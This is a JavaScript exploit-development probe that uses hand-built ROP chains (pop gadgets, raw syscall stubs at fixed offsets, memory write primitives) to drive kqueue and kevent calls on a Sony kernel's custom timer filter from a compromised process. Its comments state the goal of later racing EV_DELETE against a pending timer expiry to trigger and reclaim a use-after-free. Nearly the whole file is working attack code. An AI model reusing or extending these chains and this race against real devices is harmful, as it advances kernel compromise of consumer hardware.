// probe101 — kqueue Sony EVFILT -15 lifecycle probe (low risk).
//
// probe93 proved filter -15 attaches with EV_ADD|EV_ONESHOT (plain EV_ADD is
// EINVAL). This probe validates the full normal lifecycle:
//   kqueue -> arm a 5 ms hrt timer -> sleep 20 ms (expiry task runs) ->
//   EV_DELETE -> sleep -> errno.
// Nothing is freed while a task is pending, so no UAF is expected. If the
// normal expiry+detach path is clean, the next probe can race EV_DELETE
// against a pending expiry and reclaim the 0x68 hook.
//
// The kqueue fd is created in-chain and only known at run time, so kevent is
// issued through a raw chain:
//   pop rax,363; pop rdi,&kq_slot; mov edi,[rdi]; pop rsi,ch; pop rdx,1;
//   pop rcx,0; pop r8,0; pop r9,0; kevent_stub; pop rdi,&result; store rax
// The raw entry writes its own POC_RESULT slot, so arm/delete returns are
// logged normally.
const P101_TS_MS = 5;
const P101_IDENT = 0x4141;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;

  const KQUEUE = b + 0x1d2d0; // syscall 362
  const KEVENT = b + 0x1b4b0; // syscall 363
  const MOV_EDI = native_context.module + 0x25b5a51; // mov edi,[rdi]; ret

  const ts = malloc(16);
  write64(ts, 0);
  write64(ts + 8, P101_TS_MS * 1000000);

  const tsSleep = malloc(16);
  write64(tsSleep, 0);
  write64(tsSleep + 8, 20000000); // 20 ms

  const tsTail = malloc(16);
  write64(tsTail, 0);
  write64(tsTail + 8, 5000000); // 5 ms

  const ch = (ident, filter, flags, fflags, data, udata) => {
    const p = malloc(0x20);
    write64(p, ident);
    write16(p + 8, filter);
    write16(p + 10, flags);
    write32(p + 12, fflags);
    write64(p + 16, data);
    write64(p + 24, udata);
    return p;
  };
  const EV_ADD = 0x1;
  const EV_DELETE = 0x2;
  const EV_ONESHOT = 0x10;
  const add = ch(P101_IDENT, -15, EV_ADD | EV_ONESHOT, 0, ts, 0);
  const del = ch(P101_IDENT, -15, EV_DELETE, 0, 0, 0);

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;
  const sleep = (ptr, tag) => calls.push({ rax: 240, address: t.syscall_wrapper, args: [ptr, 0, 0, 0, 0, 0], tag });

  const kqSlot = (() => {
    const slot = backing + RESULT_OFF + (calls.length + 1) * 8;
    calls.push({ address: KQUEUE, args: [], tag: 'kq' });
    return slot;
  })();

  const rawKevent = (change, tag) => {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rax, 363,
        t.pop_rdi, kqSlot,
        MOV_EDI,
        t.pop_rsi, change,
        t.pop_rdx, 1,
        t.pop_rcx, 0,
        t.pop_r8, 0,
        t.pop_r9, 0,
        KEVENT,
        t.pop_rdi, self,
        t.store_rax,
      ],
      tag,
    });
  };

  rawKevent(add, 'arm');
  sleep(tsSleep, 'sleep20');
  rawKevent(del, 'del');
  sleep(tsTail, 'sleep5');
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [];
  return calls;
}
